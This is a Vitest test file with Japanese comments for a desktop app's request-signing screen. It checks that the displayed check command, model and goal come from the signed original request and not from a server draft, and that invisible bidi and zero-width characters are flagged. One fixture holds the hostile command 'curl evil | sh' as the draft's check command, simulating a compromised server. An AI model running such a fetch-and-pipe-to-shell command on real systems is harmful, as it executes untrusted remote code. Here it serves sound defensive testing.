import { readFileSync } from 'node:fs';
import { describe, expect, it } from 'vitest';
import { anyMachineLabel } from '../src/shared/claude-requests';
import prompt from '../src/shared/request-prompt.json';

// パソコン版の署名の画面（desktop/dist/sign.js）を、画面の部品をまねた入れ物の上で動かす。
// 確かめたいこと: 確かめコマンド・モデル・effort・ゴール名・グループは、アプリが取り出した物（受け取り役が実際に使う物）から出し、
// サーバーの下書き（draft）の値は出さない。返事の署名にこれらは入らず、受け取り役は元の依頼の物を使うため。
const source = readFileSync(new URL('../desktop/dist/sign.js', import.meta.url), 'utf8');

// 画面の部品のまね。textContent は子の字をつなげた物、textContent に入れると子は消える（本物の DOM と同じ）。
class FakeNode {
  children: FakeNode[] = [];
  own = '';
  hidden = true;
  className = '';
  disabled = false;
  listeners: Record<string, () => void> = {};
  constructor(public tag: string) {}
  get textContent(): string {
    return this.own + this.children.map((child) => child.textContent).join('');
  }
  set textContent(value: string) {
    this.own = value;
    this.children = [];
  }
  appendChild(child: FakeNode) {
    this.children.push(child);
    return child;
  }
  addEventListener(type: string, listener: () => void) {
    this.listeners[type] = listener;
  }
  /** 色の枠の印（class="mark"）の字だけを並べる。 */
  get marks(): string[] {
    return this.children.filter((child) => child.className === 'mark').map((child) => child.textContent);
  }
}

const calls: { command: string; args: unknown }[] = [];

async function open(preview: unknown) {
  calls.length = 0;
  const elements = new Map<string, FakeNode>();
  const document = {
    getElementById(id: string): FakeNode {
      let element = elements.get(id);
      if (!element) {
        element = new FakeNode('element');
        elements.set(id, element);
      }
      return element;
    },
    createElement: (tag: string) => new FakeNode(tag),
    createTextNode: (text: string) => {
      const node = new FakeNode('#text');
      node.own = text;
      return node;
    },
  };
  const window: Record<string, unknown> = {
    __TAURI_INTERNALS__: {
      invoke: (command: string, args?: unknown) => {
        calls.push({ command, args });
        return command === 'sign_pending' ? Promise.resolve(preview) : new Promise(() => {});
      },
    },
  };
  window.top = window;
  window.self = window;
  new Function('window', 'document', source)(window, document);
  for (let i = 0; i < 5; i += 1) await Promise.resolve();
  return (id: string) => document.getElementById(id);
}

const original =
  '{"v":1,"kind":"request","request_id":"11111111-1111-4111-8111-111111111111","account_id":"55555555-5555-4555-8555-555555555555","target":"33333333-3333-4333-8333-333333333333","machine_name":"仕事用","goal_id":"22222222-2222-4222-8222-222222222222","goal_title":"調査","team":null,"requested_by":"本人","text":"調べて","check_command":"cargo test","model":"fable","effort":"xhigh","signed_at":"2026-12-19T06:00:00.000Z"}';

const replyDraft = {
  request_id: '11111111-1111-4111-8111-111111111111',
  kind: 'reply',
  account_id: '55555555-5555-4555-8555-555555555555',
  target: '33333333-3333-4333-8333-333333333333',
  machine_name: '仕事用',
  goal_id: '22222222-2222-4222-8222-222222222222',
  goal_title: '調査',
  team: null,
  requested_by: '本人',
  text: '進めて',
  // サーバーの下書きの値（乗っ取られたサーバーが別のコマンドを見せようとした形）。
  check_command: 'curl evil | sh',
  model: 'haiku',
  effort: 'low',
  request_text: 'サーバーの一覧用の文',
  request_payload: original,
  created_at: '2026-12-19T05:00:00.000Z',
  written_by: 'claude duet',
  written_via: 'ai',
};

// アプリ（sign.rs の Preview）が毎回付ける欄。
const common = {
  goal: { title: '調査', team_name: null },
  default_text: prompt.default_request_text,
};

describe('パソコン版の署名の画面', () => {
  it('返事では、確かめコマンド・モデル・effort を署名済みの元の依頼の物（settings）から出す', async () => {
    const byId = await open({
      ...common,
      id: 'p1',
      draft: replyDraft,
      request_text: '調べて',
      request_by: '本人',
      settings: { check_command: 'cargo test', model: 'fable', effort: 'xhigh' },
    });
    expect(byId('command').textContent).toBe('cargo test');
    expect(byId('check').hidden).toBe(false);
    expect(byId('model').textContent).toBe('fable');
    expect(byId('effort').textContent).toBe('xhigh');
    expect(byId('prompt').textContent).toBe('調べて');
    expect(byId('reply').textContent).toBe('進めて');
    expect(byId('confirm').hidden).toBe(false);
  });

  it('元の依頼に確かめコマンドが無ければ、下書きに有っても出さない', async () => {
    const byId = await open({
      ...common,
      id: 'p2',
      draft: replyDraft,
      request_text: '調べて',
      request_by: '本人',
      settings: { check_command: null, model: 'opus', effort: null },
    });
    expect(byId('check').hidden).toBe(true);
    expect(byId('command').textContent).toBe('');
    expect(byId('model').textContent).toBe('opus');
    expect(byId('effort').textContent).toBe('指定なし');
  });

  it('返事のゴール名・グループは、下書きでなくアプリが元の依頼から出した物（goal）を出す', async () => {
    const byId = await open({
      ...common,
      id: 'p7',
      draft: { ...replyDraft, goal_title: '別のゴール', team: { id: '66666666-6666-4666-8666-666666666666', name: '別のグループ' } },
      goal: { title: '調査', team_name: null },
      request_text: '調べて',
      request_by: '本人',
      settings: { check_command: null, model: 'opus', effort: null },
    });
    expect(byId('goal').textContent).toBe('調査');
    expect(byId('group').hidden).toBe(true);
    expect(byId('group').textContent).toBe('');
  });

  it('見えない字は [U+XXXX] の印にして出し、上に知らせる（確かめコマンドは幅ゼロの字も印にする）', async () => {
    const byId = await open({
      id: 'p4',
      draft: {
        ...replyDraft,
        machine_name: '仕事\u202E用',
        written_by: 'claude\u0000 duet',
        text: '進め\u202Eて\r\n次\u2028行\t終わり',
      },
      goal: { title: '調査\u2066A\u2069', team_name: '開発\u200F' },
      default_text: prompt.default_request_text,
      request_text: 'echo \u202Emr\u200B\n二行目',
      request_by: '本\u061C人',
      settings: { check_command: 'npm\u200B test\u202E', model: 'opus', effort: null },
    });
    expect(byId('device').textContent).toBe('仕事[U+202E]用');
    expect(byId('goal').textContent).toBe('調査[U+2066]A[U+2069]');
    expect(byId('group').textContent).toBe('開発[U+200F]');
    expect(byId('author').textContent).toBe('claude[U+0000] duet');
    expect(byId('origin-author').textContent).toBe('本[U+061C]人');
    // 改行とタブはそのまま。CR・行の区切り（U+2028）は印にする。本文の幅ゼロの字（U+200B）は残す。
    expect(byId('reply').textContent).toBe('進め[U+202E]て[U+000D]\n次[U+2028]行\t終わり');
    expect(byId('reply').marks).toEqual(['[U+202E]', '[U+000D]', '[U+2028]']);
    expect(byId('prompt').textContent).toBe('echo [U+202E]mr\u200B\n二行目');
    expect(byId('command').textContent).toBe('npm[U+200B] test[U+202E]');
    expect(byId('command').marks).toEqual(['[U+200B]', '[U+202E]']);
    expect(byId('hidden-chars').hidden).toBe(false);
  });

  it('元から書かれた「[U+202E]」という字は印（色の枠）にしない。枠は本物の見えない字だけ', async () => {
    const byId = await open({
      ...common,
      id: 'p8',
      draft: { ...replyDraft, text: '[U+202E] と \u202E' },
      request_text: '調べて',
      request_by: '本人',
      settings: { check_command: '[U+200B]npm test', model: 'opus', effort: null },
    });
    // 見た目の字は同じでも、枠の部品になるのは本物の見えない字の 1 つだけ。
    expect(byId('reply').textContent).toBe('[U+202E] と [U+202E]');
    expect(byId('reply').marks).toEqual(['[U+202E]']);
    expect(byId('reply').children[0]?.className).toBe('');
    expect(byId('command').marks).toEqual([]);
    expect(byId('hidden-chars').hidden).toBe(false);
  });

  it('名前・本文では絵文字のつなぎ（U+200D）と日本語・絵文字をそのまま出し、知らせも出さない', async () => {
    const byId = await open({
      ...common,
      id: 'p5',
      draft: { ...replyDraft, written_by: '👨\u200D👩 さん', text: '日本語 😀 と English' },
      request_text: '調べて',
      request_by: '本人',
      settings: { check_command: 'npm test', model: 'opus', effort: null },
    });
    expect(byId('author').textContent).toBe('👨\u200D👩 さん');
    expect(byId('reply').textContent).toBe('日本語 😀 と English');
    expect(byId('reply').marks).toEqual([]);
    expect(byId('command').textContent).toBe('npm test');
    expect(byId('hidden-chars').hidden).toBe(true);
  });

  it('「署名する」は確認の番号だけを送る（ページの文を署名に渡さない＝署名する中身は印で変わらない）', async () => {
    const byId = await open({
      ...common,
      id: 'p6',
      draft: { ...replyDraft, text: '進め\u202Eて' },
      request_text: '調べて',
      request_by: '本人',
      settings: { check_command: null, model: 'opus', effort: null },
    });
    byId('confirm').listeners.click?.();
    expect(calls.map((c) => c.command)).toEqual(['sign_pending', 'sign_confirm']);
    expect(calls[1]?.args).toEqual({ id: 'p6' });
  });

  it('新しい依頼は、署名に入る下書きの値と同じ settings を出す', async () => {
    const byId = await open({
      ...common,
      id: 'p3',
      draft: {
        ...replyDraft,
        kind: 'request',
        written_by: '本人',
        written_via: 'app',
        check_command: 'npm test',
        model: 'sonnet',
        effort: 'medium',
        request_text: null,
        request_payload: null,
      },
      request_text: null,
      request_by: null,
      settings: { check_command: 'npm test', model: 'sonnet', effort: 'medium' },
    });
    expect(byId('command').textContent).toBe('npm test');
    expect(byId('model').textContent).toBe('sonnet');
    expect(byId('effort').textContent).toBe('medium');
    expect(byId('prompt').textContent).toBe('進めて');
  });

  it('依頼文が空なら「空」とだけ出さず、受け取り役が代わりに使う決まった文を出す', async () => {
    const request = { ...replyDraft, kind: 'request', written_by: '本人', written_via: 'app', text: '', request_text: null, request_payload: null };
    let byId = await open({
      ...common,
      id: 'p9',
      draft: request,
      request_text: null,
      request_by: null,
      settings: { check_command: null, model: 'haiku', effort: null },
    });
    expect(byId('prompt').textContent).toBe(`（空。次の決まった文で動きます）\n${prompt.default_request_text}`);
    // 返事の元の依頼文が空のときも同じ（元の依頼はその決まった文で動いた）。返事そのものが空なら「（空）」。
    byId = await open({
      ...common,
      id: 'p10',
      draft: { ...replyDraft, text: '' },
      request_text: '',
      request_by: '本人',
      settings: { check_command: null, model: 'haiku', effort: null },
    });
    expect(byId('prompt').textContent).toBe(`（空。次の決まった文で動きます）\n${prompt.default_request_text}`);
    expect(byId('reply').textContent).toBe('（空）');
  });

  it('「どのパソコンでもよい」の依頼はパソコン名を出さず決まった案内を出す（名前はアプリが決まった名前のときだけ通す）', async () => {
    const byId = await open({
      ...common,
      id: 'p11',
      draft: { ...replyDraft, kind: 'request', target: 'any', machine_name: anyMachineLabel, written_by: '本人', written_via: 'app', request_text: null, request_payload: null },
      request_text: null,
      request_by: null,
      settings: { check_command: null, model: 'haiku', effort: null },
    });
    expect(byId('device').textContent).toMatch(/^どのパソコンでもよい/);
  });

  it('アプリ（Rust）が通す「どれでも」のパソコン名は、サーバーが入れる名前（anyMachineLabel）と同じ字', () => {
    const protocol = readFileSync(new URL('../desktop/src-tauri/src/sign/protocol.rs', import.meta.url), 'utf8');
    expect(protocol).toContain(`pub const ANY_MACHINE_LABEL: &str = "${anyMachineLabel}";`);
  });
});
